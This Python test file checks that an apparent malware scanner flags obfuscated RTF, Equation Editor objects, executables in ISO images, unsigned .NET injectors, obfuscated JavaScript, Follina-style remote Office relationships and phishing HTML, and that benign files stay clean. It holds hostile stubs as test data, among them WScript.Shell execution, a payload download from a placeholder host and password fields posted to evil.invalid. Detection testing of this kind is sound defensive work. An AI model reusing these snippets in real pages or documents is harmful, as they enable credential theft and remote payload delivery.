"""Targeted unit, edge-case, and anti-FP tests for Spec 020 (DET-005)."""

from __future__ import annotations

import base64
import io
import struct
import zipfile
from pathlib import Path

import pikepdf

from malaz.analysis.clamav import ClamAVScanner
from malaz.analysis.windows_av import WindowsDefenderScanner
from malaz.core import magic
from malaz.core.dispatcher import Dispatcher, _find_disk_image_executables
from malaz.core.js_deobf import deobfuscate_js_detailed
from malaz.core.ooxml_rels import external_relationships
from malaz.core.rtf_extract import inspect_rtf_exploits, iter_rtf_objects
from malaz.models import AnalysisContext, RiskLevel, ScanResult
from malaz.pipelines import pe_pipeline as pe_mod
from malaz.pipelines.generic_pipeline import GenericPipeline
from malaz.pipelines.office_pipeline import OfficePipeline
from malaz.pipelines.pdf_pipeline import PdfPipeline
from malaz.pipelines.pe_pipeline import PePipeline
from malaz.pipelines.web_pipeline import WebContentPipeline


def _no_av_dispatcher() -> Dispatcher:
    return Dispatcher(
        av_scanner=WindowsDefenderScanner(enabled=False),
        clam_scanner=ClamAVScanner(enabled=False),
    )


def _build_ole1_object(class_name: bytes, native_data: bytes) -> bytes:
    """Build a minimal MS-OLEDS OLE1 embedded ObjectHeader."""
    cls_nul = class_name + b"\x00"
    return (
        b"\x01\x05\x00\x00"  # OLEVersion
         b"\x02\x00\x00\x00"  # FormatID = Embedded
        + struct.pack("<I", len(cls_nul))
        + cls_nul
        + struct.pack("<II", 0, 0)  # TopicName, ItemName empty
        + struct.pack("<I", len(native_data))
        + native_data
    )


def _minimal_pe_bytes(*, has_security_dir: bool = False, has_clr: bool = False, extra: bytes = b"") -> bytes:
    """Build a minimal valid PE32 binary with controllable Security & CLR directories."""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)

    pe_sig = b"PE\x00\x00"
    # Machine=i386, NumberOfSections=1, SizeOfOptionalHeader=224, Characteristics=0x0102
    coff = struct.pack("<HHIIIHH", 0x014C, 1, 0, 0, 0, 224, 0x0102)
    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x10B)  # PE32
    struct.pack_into("<I", opt, 16, 0x1000)  # AddressOfEntryPoint
    struct.pack_into("<I", opt, 28, 0x400000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)  # FileAlignment
    struct.pack_into("<I", opt, 56, 0x2000)  # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x200)  # SizeOfHeaders
    struct.pack_into("<I", opt, 92, 16)  # NumberOfRvaAndSizes
    if has_security_dir:
        # DataDirectory[4] at opt offset 96 + 4*8 = 128
        struct.pack_into("<II", opt, 96 + 4 * 8, 0x400, 0x20)
    if has_clr:
        # DataDirectory[14] at opt offset 96 + 14*8 = 208
        struct.pack_into("<II", opt, 96 + 14 * 8, 0x1000, 0x48)

    sec_raw_size = max(0x200, ((len(extra) + 0x1FF) // 0x200) * 0x200)
    sec = bytearray(40)
    sec[0:5] = b".text"
    struct.pack_into("<IIII", sec, 8, sec_raw_size, 0x1000, sec_raw_size, 0x200)
    struct.pack_into("<I", sec, 36, 0x60000020)

    headers = bytes(dos) + pe_sig + coff + bytes(opt) + bytes(sec)
    headers = headers.ljust(0x200, b"\x00")
    body = extra.ljust(sec_raw_size, b"\x00")
    return headers + body


# === Package A: RTF ===

def test_rtf_obfuscated_header_detected_and_flagged(tmp_path: Path):
    """Spec 020 (Paket A): {\\rt without trailing 'f' routes to RTF and flags RTF_OBFUSCATED_HEADER."""
    raw = b"{\\rt1\\ansi\\deff0 Hello}"
    assert magic.detect(raw).type == "rtf"
    assert magic.detect(b"  \x00{\\RT1\\ansi}").type == "rtf"
    assert inspect_rtf_exploits(raw).obfuscated_header is True
    assert inspect_rtf_exploits(b"{\\rtf1\\ansi Hello}").obfuscated_header is False

    f = tmp_path / "obf.rtf"
    f.write_bytes(raw)
    res = _no_av_dispatcher().scan_path(f)
    ids = {i.rule_id for i in res.all_indicators()}
    assert res.detected_type == "rtf"
    assert "RTF_OBFUSCATED_HEADER" in ids
    assert res.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)


def test_rtf_ole1_unwrapping_and_equation_exploit():
    """Spec 020 (Paket A): OLE1 ObjectHeader in obfuscated \\objdata unwraps & flags Equation.3."""
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1 = _build_ole1_object(b"Equation.3", ole_payload)
    # Obfuscated: no space after \objdata, nested {\*\ignorable} group inside hex
    hex_str = ole1.hex().encode("ascii")
    rtf = (
        b"{\\rtf1\\object\\objemb\\objupdate{\\objdata"
        + hex_str[:16]
        + b"{\\*\\junk 1234deadbeef}"
        + hex_str[16:]
        + b"}}"
    )
    extracted = list(iter_rtf_objects(rtf))
    assert len(extracted) == 1
    assert extracted[0][0].startswith("embedded_ole_")
    assert extracted[0][1] == ole_payload

    findings = inspect_rtf_exploits(rtf)
    assert findings.equation_editor is True
    assert findings.auto_object is True
    assert "Equation.3" in findings.object_classes

    ctx = AnalysisContext(path=Path("eq.rtf"), data=rtf, size=len(rtf), detected_type="rtf")
    inds = GenericPipeline().analyze(ctx)
    ids = {i.rule_id for i in inds}
    assert "RTF_EQUATION_EXPLOIT" in ids
    assert "RTF_ACTIVE_OBJECT" in ids


def test_rtf_benign_plain_stays_clean():
    raw = b"{\\rtf1\\ansi\\deff0 Regular business letter text.}"
    findings = inspect_rtf_exploits(raw)
    assert not findings.obfuscated_header
    assert not findings.equation_editor
    assert not findings.auto_object
    assert not findings.external_field


# === Package B: Disk-Image MOTW-Bypass ===

def test_disk_image_executable_rule_fires_and_benign_stays_clean(tmp_path: Path, monkeypatch):
    """Spec 020 (Paket B): ISO containing an executable emits ARCH_DISK_IMAGE_EXECUTABLE (30)."""
    iso_bytes = b"\x00" * 0x8001 + b"CD001" + b"\x00" * 2048

    disp = _no_av_dispatcher()
    monkeypatch.setattr(
        disp,
        "_scan_sevenzip_members",
        lambda data, depth, sz_suffix, budget, truncated_prefix: [
            ScanResult(path="payload.exe", detected_type="pe")
        ],
    )
    iso_path = tmp_path / "lure.iso"
    iso_path.write_bytes(iso_bytes)
    res = disp.scan_path(iso_path)
    ids = {i.rule_id for i in res.all_indicators()}
    assert "ARCH_DISK_IMAGE_EXECUTABLE" in ids
    assert res.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)

    # Benign ISO containing only a text document must NOT fire ARCH_DISK_IMAGE_EXECUTABLE
    monkeypatch.setattr(
        disp,
        "_scan_sevenzip_members",
        lambda data, depth, sz_suffix, budget, truncated_prefix: [
            ScanResult(path="readme.txt", detected_type="text")
        ],
    )
    res_benign = disp.scan_path(iso_path)
    assert "ARCH_DISK_IMAGE_EXECUTABLE" not in {i.rule_id for i in res_benign.all_indicators()}
    assert _find_disk_image_executables([ScanResult(path="sub/doc.pdf", detected_type="pdf")]) == []


# === Package C: PE In-Memory PE_UNSIGNED + .NET ===

def test_pe_in_memory_unsigned_and_dotnet_heuristics(monkeypatch):
    """Spec 020 (Paket C): in-memory unsigned PE gets PE_UNSIGNED; unsigned .NET gets PE_DOTNET_SUSPICIOUS."""
    monkeypatch.setattr(pe_mod, "_signature_facts", lambda ctx: None)
    pipe = PePipeline()

    # 1. In-memory unsigned PE (non-existent path, empty Security Dir) -> PE_UNSIGNED
    pe_nosig = _minimal_pe_bytes(has_security_dir=False)
    ctx_mem = AnalysisContext(
        path=Path("archive.zip::inner.exe"),
        data=pe_nosig,
        size=len(pe_nosig),
        detected_type="pe",
    )
    ids_mem = {i.rule_id for i in pipe.analyze(ctx_mem)}
    assert "PE_UNSIGNED" in ids_mem

    # 2. In-memory PE WITH Security Dir -> NO structural PE_UNSIGNED
    pe_sig = _minimal_pe_bytes(has_security_dir=True)
    ctx_sig = AnalysisContext(
        path=Path("archive.zip::signed.exe"),
        data=pe_sig,
        size=len(pe_sig),
        detected_type="pe",
    )
    assert "PE_UNSIGNED" not in {i.rule_id for i in pipe.analyze(ctx_sig)}

    # 3. Unsigned .NET PE with injection APIs -> PE_DOTNET_SUSPICIOUS (30)
    pe_dn = _minimal_pe_bytes(
        has_clr=True,
        extra=b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00",
    )
    ctx_dn = AnalysisContext(
        path=Path("archive.zip::agent.exe"),
        data=pe_dn,
        size=len(pe_dn),
        detected_type="pe",
    )
    dn_inds = {i.rule_id: i for i in pipe.analyze(ctx_dn)}
    assert "PE_DOTNET_SUSPICIOUS" in dn_inds
    assert dn_inds["PE_DOTNET_SUSPICIOUS"].weight == 30

    # 4. Validly signed .NET PE with same strings -> NO PE_DOTNET_SUSPICIOUS
    monkeypatch.setattr(pe_mod, "authenticode_status", lambda ctx: "Valid")
    assert "PE_DOTNET_SUSPICIOUS" not in {i.rule_id for i in pipe.analyze(ctx_dn)}

    # 5. Benign unsigned .NET PE with only SmtpClient (no capture API) -> NO PE_DOTNET_SUSPICIOUS
    monkeypatch.setattr(pe_mod, "authenticode_status", lambda ctx: "NotSigned")
    pe_benign_dn = _minimal_pe_bytes(has_clr=True, extra=b"SmtpClient\x00System.Net.Mail\x00")
    ctx_bdn = AnalysisContext(
        path=Path("archive.zip::mailer.exe"),
        data=pe_benign_dn,
        size=len(pe_benign_dn),
        detected_type="pe",
    )
    assert "PE_DOTNET_SUSPICIOUS" not in {i.rule_id for i in pipe.analyze(ctx_bdn)}


# === Package D: HTML & JS Deobfuscation ===

def test_js_deobf_apply_split_join_and_dean_edwards():
    """Spec 020 (Paket D.1): fromCharCode.apply, split().join(), and Dean Edwards unpack cleanly."""
    r1 = deobfuscate_js_detailed(
        "var s = String.fromCharCode.apply(null, [0x63, 0x6d, 0x64, 0x2e, 0x65, 0x78, 0x65]);"
    )
    assert "cmd.exe" in r1.text

    r2 = deobfuscate_js_detailed('var x = "p#o#w#e#r#s#h#e#l#l".split("#").join("");')
    assert "powershell" in r2.text
    assert "js_split_join" in r2.techniques

    packed = "eval(function(p,a,c,k,e,d){return p}('0(1)',10,2,'eval|powershell'.split('|')))"
    r3 = deobfuscate_js_detailed(packed)
    assert "eval(powershell)" in r3.text
    assert "dean_edwards_packer" in r3.high_confidence_techniques


def test_html_variable_indirection_and_stubs():
    """Spec 020 (Paket D.2): variable-indirection atob sink and external iframe/script stubs."""
    pipe = WebContentPipeline()
    b64 = base64.b64encode(b"<p>hello world obfuscated payload string here</p>").decode("ascii")
    html_var = f'<html><script>var payload = atob("{b64}"); document.write(payload);</script></html>'.encode()
    ctx = AnalysisContext(path=Path("lure.html"), data=html_var, size=len(html_var), detected_type="html")
    ids = {i.rule_id for i in pipe.analyze(ctx)}
    assert "HTML_OBFUSCATED_SCRIPT" in ids

    stub_iframe = b'<html><body><iframe src="https://phish-portal.invalid/login"></iframe></body></html>'
    ctx2 = AnalysisContext(
        path=Path("stub.html"), data=stub_iframe, size=len(stub_iframe), detected_type="html"
    )
    assert "HTML_EXTERNAL_REDIRECT" in {i.rule_id for i in pipe.analyze(ctx2)}

    # Benign HTML page with substantial visible text + external script stays clean
    benign_html = (
        b"<html><body><h1>Documentation</h1><p>"
        + b"Legitimate guide content describing offline security tooling. " * 6
        + b'</p><script src="https://cdn.example.org/app.js"></script></body></html>'
    )
    ctx3 = AnalysisContext(
        path=Path("docs.html"), data=benign_html, size=len(benign_html), detected_type="html"
    )
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in pipe.analyze(ctx3)}


# === Package E: Script Hardening ===

def test_script_wsh_activex_and_remote_action():
    """Spec 020 (Paket E): WSH ActiveX .Run() and script+token+URL escalate; IE XHR polyfill stays GREEN."""
    pipe = GenericPipeline()

    js_wsh = b'var s = new ActiveXObject("WScript.Shell"); s.Run("calc.exe");'
    ctx1 = AnalysisContext(path=Path("drop.js"), data=js_wsh, size=len(js_wsh), detected_type="js")
    assert "GEN_LOLBIN_ABUSE" in {i.rule_id for i in pipe.analyze(ctx1)}

    js_url = (
        b'var x = new ActiveXObject("MSXML2.XMLHTTP"); '
        b'x.open("GET", "https://payload-host.invalid/a.bin", false);'
    )
    ctx2 = AnalysisContext(path=Path("dl.js"), data=js_url, size=len(js_url), detected_type="js")
    inds2 = {i.rule_id: i for i in pipe.analyze(ctx2)}
    assert inds2["GEN_SUSPICIOUS_STRINGS"].weight == 25

    # Benign IE polyfill without WSH execution or external URL stays GREEN (weight 0)
    js_polyfill = b'function xhr() { return new ActiveXObject("Microsoft.XMLHTTP"); }'
    ctx3 = AnalysisContext(
        path=Path("polyfill.js"), data=js_polyfill, size=len(js_polyfill), detected_type="js"
    )
    inds3 = pipe.analyze(ctx3)
    assert all(i.weight == 0 for i in inds3)


# === Package F: OOXML Active Rels & PDF Decrypted Action Graph ===

def test_ooxml_active_external_rel_and_benign_hyperlink():
    """Spec 020 (Paket F.1): external oleObject/mhtml escalate to 30; hyperlink stays 5."""
    def _make_docx(rel_type: str, target: str) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr(
                "word/_rels/document.xml.rels",
                '<?xml version="1.0"?><Relationships '
                'xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" '
                'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                f'relationships/{rel_type}" '
                f'Target="{target}" TargetMode="External"/></Relationships>',
            )
        return buf.getvalue()

    follina = _make_docx("oleObject", "  https://evil.invalid/exploit.html!")
    assert external_relationships(follina) == [("oleObject", "https://evil.invalid/exploit.html!")]
    ctx_f = AnalysisContext(path=Path("follina.docx"), data=follina, size=len(follina), detected_type="zip")
    inds_f = {i.rule_id: i for i in OfficePipeline()._ooxml_rels_analysis(ctx_f)}
    assert "OFFICE_REMOTE_TEMPLATE" in inds_f
    assert inds_f["OFFICE_REMOTE_TEMPLATE"].weight == 30

    mshtml = _make_docx("hyperlink", "mhtml:http://evil.invalid/x.mht!x.html")
    ctx_m = AnalysisContext(path=Path("cve.docx"), data=mshtml, size=len(mshtml), detected_type="zip")
    assert "OFFICE_REMOTE_TEMPLATE" in {i.rule_id for i in OfficePipeline()._ooxml_rels_analysis(ctx_m)}

    benign = _make_docx("hyperlink", "https://example.org/manual")
    ctx_b = AnalysisContext(path=Path("ok.docx"), data=benign, size=len(benign), detected_type="zip")
    inds_b = {i.rule_id: i for i in OfficePipeline()._ooxml_rels_analysis(ctx_b)}
    assert "OFFICE_REMOTE_TEMPLATE" not in inds_b
    assert inds_b["OFFICE_EXTERNAL_REL"].weight == 5


def test_pdf_decrypted_objstm_gotor_detected():
    """Spec 020 (Paket F.2): owner-encrypted PDF with /GoToR inside /ObjStm triggers PDF_GOTO_EXTERNAL."""
    pdf = pikepdf.new()
    pdf.add_blank_page()
    pdf.Root.OpenAction = pikepdf.Dictionary(
        S=pikepdf.Name("/GoToR"),
        F=pikepdf.String("\\\\evil.invalid\\share\\doc.pdf"),
    )
    buf = io.BytesIO()
    pdf.save(
        buf,
        object_stream_mode=pikepdf.ObjectStreamMode.generate,
        encryption=pikepdf.Encryption(owner="secret-owner", user=""),
    )
    raw = buf.getvalue()
    ctx = AnalysisContext(path=Path("enc.pdf"), data=raw, size=len(raw), detected_type="pdf")
    inds = {i.rule_id for i in PdfPipeline().analyze(ctx)}
    assert "PDF_GOTO_EXTERNAL" in inds
    assert "PDF_KW_OpenAction" in inds


# === Review Hardening Regressions (Spec 020) ===

def test_pe_pipeline_accepts_string_ctx_path(monkeypatch):
    """PePipeline._structure must accept str ctx.path without AttributeError."""
    monkeypatch.setattr(pe_mod, "_signature_facts", lambda ctx: None)
    pe_bytes = _minimal_pe_bytes(has_security_dir=False)
    ctx = AnalysisContext(
        path="virtual_member.exe",  # type: ignore[arg-type]
        data=pe_bytes,
        size=len(pe_bytes),
        detected_type="pe",
    )
    ids = {i.rule_id for i in PePipeline().analyze(ctx)}
    assert "PE_UNSIGNED" in ids


def test_js_split_join_clean_large_file_no_false_limit():
    """Clean JS > max_output with variable .split()/.join() must not trigger limit_hit."""
    from malaz.core.js_deobf import _decode_split_join_literals

    big_clean = "var a = line.split(','); var b = a.join(';');\n" * 3000
    out, chg, hi, lim = _decode_split_join_literals(big_clean, max_output=65536)
    assert out == big_clean
    assert chg is False
    assert hi is False
    assert lim is False


def test_dean_edwards_tabs_custom_delim_multi_block_and_exact_bound():
    """Dean Edwards unpacker handles tabs, custom .split('^'), decoy first block, and max_output."""
    from malaz.core.js_deobf import _decode_dean_edwards_packer

    de_tab = "eval(function(\tp,a,c,k,e,d){return p}('0(1)',10,2,'eval|powershell'.split('|')))"
    out_tab, chg_tab, _ = _decode_dean_edwards_packer(de_tab)
    assert chg_tab is True
    assert out_tab.splitlines()[-1] == "eval(powershell)"

    de_caret = "eval(function(p,a,c,k,e,d){return p}('0(1)',10,2,'eval^powershell'.split('^')))"
    out_c, chg_c, _ = _decode_dean_edwards_packer(de_caret)
    assert chg_c is True
    assert out_c.splitlines()[-1] == "eval(powershell)"

    de_multi = (
        "eval(function(p,a,c,k,e,d){return p}('0()',10,1,'noop'.split('|')));\n"
        "eval(function(p,a,c,k,e,d){return p}('0(1)',10,2,'eval|powershell'.split('|')))"
    )
    out_m, chg_m, _ = _decode_dean_edwards_packer(de_multi)
    assert chg_m is True
    assert "eval(powershell)" in out_m.splitlines()[-1]

    de_exact = "eval(function(p,a,c,k,e,d){return p}('0(1)',10,2,'eval|powershell'.split('|')))"
    limit = len("eval(powershell)")
    out_e, chg_e, lim_e = _decode_dean_edwards_packer(de_exact, max_output=limit)
    assert chg_e is True
    assert lim_e is True
    assert len(out_e) <= limit


def test_rtf_nested_objdata_bin_skip_and_decoy_resistance():
    r"""RTF extractor resists nested decoy \objdata, \binN hex noise, and 20 small decoys."""
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1 = _build_ole1_object(b"Equation.3", ole_payload)
    hex_ole = ole_payload.hex().encode("ascii")
    hex_ole1 = ole1.hex().encode("ascii")

    # 1. Nested sibling {\objdata ...} after a decoy {\objdata {aabb}...}
    rtf_nested = b"{\\rtf1{\\objdata {aabb}{\\objdata " + hex_ole + b"}}}"
    objs = list(iter_rtf_objects(rtf_nested))
    assert len(objs) == 1
    assert objs[0][1] == ole_payload

    # 2. \bin4 with hex-looking bytes inside \objdata must be skipped as binary, not hex
    rtf_bin = b"{\\rtf1{\\objdata \\bin4 dead" + hex_ole + b"}}"
    objs_bin = list(iter_rtf_objects(rtf_bin))
    assert len(objs_bin) == 1
    assert objs_bin[0][1] == ole_payload

    # 3. 20 tiny decoy \objdata blobs before Equation.3 must not blind inspect_rtf_exploits
    decoys = b"{\\objdata 0000000000000000}" * 20
    rtf_decoys = b"{\\rtf1" + decoys + b"{\\objdata " + hex_ole1 + b"}}"
    assert inspect_rtf_exploits(rtf_decoys).equation_editor is True


def test_web_pipeline_anti_fp_for_fromcharcode_spa_and_youtube_embed():
    """Benign single-arg fromCharCode + array, CDN SPA index.html, and YouTube embed stay clean."""
    pipe = WebContentPipeline()

    # 1. Single-arg String.fromCharCode followed by an 8-element array + innerHTML
    benign_fcc = (
        b"<html><body><div id='x'></div><script>"
        b"var ch = String.fromCharCode(65);"
        b"var months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug'];"
        b"document.getElementById('x').innerHTML = ch + months[0];"
        b"</script></body></html>"
    )
    ctx_fcc = AnalysisContext(
        path=Path("app.html"), data=benign_fcc, size=len(benign_fcc), detected_type="html"
    )
    assert "HTML_OBFUSCATED_SCRIPT" not in {i.rule_id for i in pipe.analyze(ctx_fcc)}

    # 2. Benign CDN SPA index.html must stay clean
    benign_spa = (
        b"<!doctype html><html><head><title>App</title></head>"
        b'<body><div id="root"></div>'
        b'<script src="https://cdn.jsdelivr.net/npm/react@18/umd/react.production.min.js"></script>'
        b"</body></html>"
    )
    ctx_spa = AnalysisContext(
        path=Path("index.html"), data=benign_spa, size=len(benign_spa), detected_type="html"
    )
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in pipe.analyze(ctx_spa)}

    # 3. Benign YouTube embed with heading must stay clean
    benign_yt = (
        b"<!doctype html><html><body><h2>Demo Video</h2>"
        b'<iframe src="https://www.youtube.com/embed/dQw4w9WgXcQ"></iframe>'
        b"</body></html>"
    )
    ctx_yt = AnalysisContext(
        path=Path("video.html"), data=benign_yt, size=len(benign_yt), detected_type="html"
    )
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in pipe.analyze(ctx_yt)}

    # 4. Suspicious IP-literal <script src> stub MUST still fire HTML_EXTERNAL_REDIRECT
    bad_script = b'<html><body><script src="http://198.51.100.42/loader.js"></script></body></html>'
    ctx_bad = AnalysisContext(
        path=Path("stub.html"), data=bad_script, size=len(bad_script), detected_type="html"
    )
    assert "HTML_EXTERNAL_REDIRECT" in {i.rule_id for i in pipe.analyze(ctx_bad)}


def test_pdf_benign_openaction_page_destination_array_not_flagged():
    """Compressed PDF with harmless /OpenAction [page /Fit] Array must NOT fire PDF_KW_OpenAction."""
    pdf = pikepdf.new()
    pdf.add_blank_page()
    pdf.Root.OpenAction = pikepdf.Array([pdf.pages[0].obj, pikepdf.Name("/Fit")])
    buf = io.BytesIO()
    pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.generate)
    raw = buf.getvalue()
    ctx = AnalysisContext(path=Path("fit.pdf"), data=raw, size=len(raw), detected_type="pdf")
    ids = {i.rule_id for i in PdfPipeline().analyze(ctx)}
    assert "PDF_KW_OpenAction" not in ids


def test_dean_edwards_memory_amplification_bomb_bounded():
    """F-01: Dean Edwards bomb (50k tokens x 100 KiB symbol -> ~5 GB) aborts in O(max_output) RAM."""
    import tracemalloc

    from malaz.core.js_deobf import _decode_dean_edwards_packer

    payload = "0 " * 50_000
    big_sym = "A" * 100_000
    bomb = f"eval(function(p,a,c,k,e,d){{return p}}('{payload}',10,1,'{big_sym}'.split('|')))"

    tracemalloc.start()
    try:
        out, chg, lim = _decode_dean_edwards_packer(bomb, max_output=65_536)
        _cur, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()

    assert chg is False
    assert lim is True
    assert out == bomb
    # Strictly bounded well below gigabyte-scale amplification
    assert peak < 5 * 1024 * 1024

    res = deobfuscate_js_detailed(bomb, explicit_script=True)
    assert res.limit_hit is True

    # Trailing bomb padding must not hide already-unpacked prefix payload
    payload_pad = "0(1); " + "2 " * 50_000
    bomb_pad = (
        "eval(function(p,a,c,k,e,d){return p}("
        f"'{payload_pad}',10,3,'eval|WScript.Shell|{big_sym}'.split('|')))"
    )
    out_pad, chg_pad, lim_pad = _decode_dean_edwards_packer(bomb_pad, max_output=65_536)
    assert chg_pad is True
    assert lim_pad is True
    assert "eval(WScript.Shell)" in out_pad
    assert len(out_pad) <= 65_536

    # Block 2 exceeding remaining budget preserves block 1 + limit_hit within max_output
    blk = (
        "eval(function(p,a,c,k,e,d){return p}('"
        + ("0 " * 500)
        + "',10,1,'"
        + ("B" * 80)
        + "'.split('|')));\n"
    )
    out_b2, chg_b2, lim_b2 = _decode_dean_edwards_packer(blk + blk, max_output=65_536)
    assert chg_b2 is True
    assert lim_b2 is True
    assert len(out_b2) <= 65_536


def test_dean_edwards_block_cap_sets_limit_hit():
    """F-03: Exactly 8 Dean Edwards blocks stay clean; 9th block sets limit_hit=True."""
    from malaz.core.js_deobf import _decode_dean_edwards_packer

    block = "eval(function(p,a,c,k,e,d){return p}('0(1)',10,2,'eval|x'.split('|')));\n"
    out8, chg8, lim8 = _decode_dean_edwards_packer(block * 8, max_output=65_536)
    assert chg8 is True
    assert lim8 is False
    assert out8.count("eval(x)") == 8

    out9, chg9, lim9 = _decode_dean_edwards_packer(block * 9, max_output=65_536)
    assert chg9 is True
    assert lim9 is True
    assert out9.count("eval(x)") == 8

    res9 = deobfuscate_js_detailed(block * 9, explicit_script=True)
    assert res9.limit_hit is True


def test_split_join_expansion_budget_stops_pre_cap():
    """F-05: Expanding .split('#').join('XXXXXXXX') stops at max_output and preserves limit_hit."""
    from malaz.core.js_deobf import _decode_split_join_literals

    item = "'" + ("a#" * 200) + "'.split('#').join('XXXXXXXX');\n"
    # Single expanding literal larger than max_output
    out1, chg1, _hi1, lim1 = _decode_split_join_literals(item, max_output=512)
    assert chg1 is False
    assert lim1 is True
    assert out1 == item

    # First edit fits, second edit exceeds max_output -> partial edit applied, limit_hit preserved
    two = "'a#b#c'.split('#').join('');\n" + item
    out2, chg2, _hi2, lim2 = _decode_split_join_literals(two, max_output=512)
    assert chg2 is True
    assert lim2 is True
    assert '"abc"' in out2
    assert len(out2) <= 512


def test_html_innerhtml_and_insertadjacenthtml_indirection():
    """F-02: Variable indirection with .innerHTML= / .insertAdjacentHTML( fires HTML_OBFUSCATED_SCRIPT."""
    pipe = WebContentPipeline()
    b64 = base64.b64encode(b"<p>hello world obfuscated payload string here</p>").decode("ascii")

    html_inner = (
        f'<html><body><script>var p = atob("{b64}"); '
        "document.body.innerHTML = p;</script></body></html>"
    ).encode()
    ctx1 = AnalysisContext(
        path=Path("inner.html"), data=html_inner, size=len(html_inner), detected_type="html"
    )
    assert "HTML_OBFUSCATED_SCRIPT" in {i.rule_id for i in pipe.analyze(ctx1)}

    html_adj = (
        f'<html><body><script>var p = atob("{b64}"); '
        f'el.insertAdjacentHTML("beforeend", p);</script></body></html>'
    ).encode()
    ctx2 = AnalysisContext(path=Path("adj.html"), data=html_adj, size=len(html_adj), detected_type="html")
    assert "HTML_OBFUSCATED_SCRIPT" in {i.rule_id for i in pipe.analyze(ctx2)}

    html_plus = (
        f'<html><body><script>var p = atob("{b64}"); '
        "el.innerHTML += p;</script></body></html>"
    ).encode()
    ctx_plus = AnalysisContext(
        path=Path("plus.html"), data=html_plus, size=len(html_plus), detected_type="html"
    )
    assert "HTML_OBFUSCATED_SCRIPT" in {i.rule_id for i in pipe.analyze(ctx_plus)}

    # Anti-FP: equality comparisons (== on innerHTML or location.href) and dotted foo.eval()
    html_cmp = (
        f'<html><body><script>var p = atob("{b64}"); '
        'if (el.innerHTML == "ok" || location.href == "https://example.org/x") { foo.eval(p); }'
        "</script></body></html>"
    ).encode()
    ctx3 = AnalysisContext(path=Path("cmp.html"), data=html_cmp, size=len(html_cmp), detected_type="html")
    assert "HTML_OBFUSCATED_SCRIPT" not in {i.rule_id for i in pipe.analyze(ctx3)}


def test_html_inline_event_redirects_and_password_exfil_paths():
    """F-04: Inline event-handler redirects, new password attributes, and new Image()/.action= exfil."""
    pipe = WebContentPipeline()

    # 1. Inline onload redirect -> HTML_EXTERNAL_REDIRECT (weight 20)
    ev_redir = b'<html><body onload="location.href=\'https://phish-portal.invalid/login\'"></body></html>'
    ctx_r = AnalysisContext(path=Path("r.html"), data=ev_redir, size=len(ev_redir), detected_type="html")
    inds_r = {i.rule_id: i for i in pipe.analyze(ctx_r)}
    assert "HTML_EXTERNAL_REDIRECT" in inds_r
    assert inds_r["HTML_EXTERNAL_REDIRECT"].weight == 20

    # 2. Localhost-subdomain and localhost:port@evil userinfo bypasses must still be caught
    for name, url in (
        ("sub.html", b"https://localhost.evil.invalid/login"),
        ("uinfo.html", b"https://localhost:80@evil.invalid/login"),
        ("uinfo127.html", b"https://127.0.0.1:443@evil.invalid/login"),
    ):
        ev_sub = b'<html><body onload="location.href=\'' + url + b'\'"></body></html>'
        ctx_sub = AnalysisContext(path=Path(name), data=ev_sub, size=len(ev_sub), detected_type="html")
        assert "HTML_EXTERNAL_REDIRECT" in {i.rule_id for i in pipe.analyze(ctx_sub)}, name

    # 3. Genuine localhost inline redirect stays clean
    ev_loc = b'<html><body onload="location.href=\'http://localhost:8080/app\'"></body></html>'
    ctx_loc = AnalysisContext(path=Path("loc.html"), data=ev_loc, size=len(ev_loc), detected_type="html")
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in pipe.analyze(ctx_loc)}

    # 4. Long article (>= 200 visible chars) with button onclick redirect stays clean
    article = (
        b"<html><body><h1>Security Guide</h1><p>"
        + b"Detailed offline documentation explaining safe archive inspection workflows. " * 4
        + b'</p><button onclick="location.href=\'https://docs.example.org/next\'">Next</button>'
        + b"</body></html>"
    )
    ctx_art = AnalysisContext(path=Path("art.html"), data=article, size=len(article), detected_type="html")
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in pipe.analyze(ctx_art)}

    # 5. autocomplete="current-password" + new Image() exfil -> HTML_CREDENTIAL_FORM (25)
    phish_img = (
        b'<html><body><input type="text" autocomplete="current-password">'
        b'<script>var img = new Image(); img.src = "https://evil.invalid/log?p=" + x;</script>'
        b"</body></html>"
    )
    ctx_img = AnalysisContext(
        path=Path("img.html"), data=phish_img, size=len(phish_img), detected_type="html"
    )
    inds_img = {i.rule_id: i for i in pipe.analyze(ctx_img)}
    assert "HTML_CREDENTIAL_FORM" in inds_img
    assert inds_img["HTML_CREDENTIAL_FORM"].weight == 25

    # 6. name="passwd" + .action = external URL -> HTML_CREDENTIAL_FORM
    phish_act = (
        b'<html><body><form><input name="passwd"></form>'
        b'<script>document.forms[0].action = "https://evil.invalid/steal";</script>'
        b"</body></html>"
    )
    ctx_act = AnalysisContext(
        path=Path("act.html"), data=phish_act, size=len(phish_act), detected_type="html"
    )
    assert "HTML_CREDENTIAL_FORM" in {i.rule_id for i in pipe.analyze(ctx_act)}

    # 7. id="login-password" + external form action -> HTML_CREDENTIAL_FORM
    phish_id = (
        b'<html><body><form action="https://evil.invalid/post">'
        b'<input id="login-password"></form></body></html>'
    )
    ctx_id = AnalysisContext(path=Path("id.html"), data=phish_id, size=len(phish_id), detected_type="html")
